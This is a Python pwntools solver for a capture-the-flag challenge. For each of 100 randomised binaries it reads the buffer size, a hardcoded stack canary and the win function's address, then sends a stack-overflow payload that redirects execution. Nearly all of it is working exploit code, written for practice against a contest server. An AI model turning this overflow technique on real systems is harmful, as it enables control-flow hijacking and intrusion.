#!/usr/bin/env python3
"""Automated solver (pwntools): wins all 100 rounds, one binary per round.

Usage:
    python3 solve.py <instance-host>     # production, via ncat --ssl :9305
    python3 solve.py --local [port]      # local testing against 127.0.0.1

Each round the server replies with the base64-encoded randomized
binary. Recover from it, per round:
  - win address   (ELF symbol `win`)
  - buffer size   (`sub rsp, BUF_SIZE + 16` in `vuln`)
  - canary value  (`movabs rax, CANARY` in `vuln`)
and reply base64(payload):
    b"A" * buffer_size + canary + b"B" * 8 + win_address
"""
import base64
import os
import re
import tempfile

from pwn import *

context.log_level = 'error'


def connect(args):
    if args and args[0] == '--local':
        port = int(args[1]) if len(args) > 1 else 1337
        return remote('127.0.0.1', port)
    return process(['ncat', '--ssl', args[0], '9305'])


def analyze(path):
    elf = ELF(path)
    win = elf.symbols['win']
    dis = elf.disasm(elf.symbols['vuln'], 0x100)
    buf_size = int(re.search(r'sub\s+rsp,\s*0x([0-9a-f]+)', dis).group(1), 16) - 16
    canary = int(re.search(r'movabs\s+rax,\s*0x([0-9a-f]+)', dis).group(1), 16)
    return win, buf_size, canary


def main():
    import sys
    p = connect(sys.argv[1:])
    tmp = tempfile.NamedTemporaryFile(delete=False)
    tmp.close()
    try:
        i = 0
        while True:
            try:
                line = p.recvline()
            except EOFError:
                break
            if not line:
                break
            if b'Congratulations' in line:
                print(line.decode(errors='replace').strip())
                break
            if line.strip() != b'ELFSTART':
                continue
            binary = base64.b64decode(p.recvuntil(b'\nELFEND')[:-len(b'\nELFEND')].strip())
            # print(binary)
            # print(binary)
            # p.recvuntil(b'\nELFEND'[:-len(b'\nELFEND')])  # ELFEND
            # p.interactive()
            with open(tmp.name, 'wb') as f:
                f.write(binary)
            win, buf_size, canary = analyze(tmp.name)
            payload = (b'A' * buf_size + p64(canary)
                       + b'B' * 8 + p64(win))
            p.sendline(base64.b64encode(payload))
            # p.interactive()
            print(i)
            print(p.recvline().decode(errors='replace').strip())
            i+=1
    finally:
        os.unlink(tmp.name)


if __name__ == '__main__':
    main()
